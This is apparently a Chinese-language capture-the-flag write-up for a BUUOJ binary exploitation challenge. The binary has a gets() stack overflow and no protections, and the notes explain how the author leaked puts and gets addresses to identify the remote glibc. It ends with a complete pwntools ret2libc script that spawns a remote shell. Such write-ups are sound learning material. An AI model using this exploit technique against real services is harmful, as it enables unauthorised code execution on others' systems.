

- [[#然后查看了一下没binsh没system，首先考虑到的就是glibc利用|然后查看了一下没binsh没system，首先考虑到的就是glibc利用]]
- [[#exp：|exp：]]




![Pasted image 20260415181639.png](<../pictures/Pasted image 20260415181639.png>)


- 很简单啊，直接gets经典栈溢出漏洞。
- 看了一眼cheksec，我去，防护什么的一个没开，全是红灯

![Pasted image 20260415181800.png](<../pictures/Pasted image 20260415181800.png>)

# 然后查看了一下没binsh没system，首先考虑到的就是glibc利用

![Pasted image 20260415181653.png](<../pictures/Pasted image 20260415181653.png>)

本地验证可行，远程打靶的时候，发现timeout: the monitored command dumped core\n

![Pasted image 20260415182037.png](<../pictures/Pasted image 20260415182037.png>)

需要找到目标服务器的glibc版本号，

这里泄露了puts和gets，但是填两个的时候找不到glibc，只填puts可以得到

然后就是多运行几次找到不变的那几位地址就行了。

这里puts是 0x9c0， gets是 0x0b00a


![Pasted image 20260415181653.png](<../pictures/Pasted image 20260415181653.png>)





# exp：

```python
from pwn import *
# from LibcSearcher import *

context(arch='amd64', os='linux', log_level='debug')
p = process('./a')
p = remote('node5.buuoj.cn', 29355)
elf = ELF('./a')
libc = ELF('./libc6_2.27-0ubuntu2_amd64.so')
p.recvuntil(b'tell me your name\n')
p.sendline(b'no')

puts_plt = elf.plt['puts']
puts_got = elf.got['puts']
gets_got = elf.got['gets']
rdi_ret = 0x0000000000400713
main_addr = 0x400636

payload = b'a' * 0x28 + p64(rdi_ret) + p64(puts_got) + p64(puts_plt)
payload += p64(rdi_ret) + p64(gets_got) + p64(puts_plt)
payload += p64(main_addr)

p.recvuntil(b'What do you want to say to me?\n')
p.sendline(payload)
leak1 = u64(p.recv(6).ljust(8, b'\x00'))
leak2 = u64(p.recv(6).ljust(8, b'\x00'))
print(hex(leak1), hex(leak2))
libc.address = leak1 - libc.symbols['puts']
# libc = LibcSearcher('puts', leak)
# system = libc.dump('system')
# binsh = libc.dump('str_bin_sh')
system = libc.symbols['system']
binsh = next(libc.search(b'/bin/sh'))

p.recvuntil(b'tell me your name\n')
p.sendline(b'no')

payload = b'a' * 0x28 + p64(rdi_ret) + p64(binsh) + p64(system)
p.recvuntil(b'What do you want to say to me?\n')
p.sendline(payload)
p.interactive()

```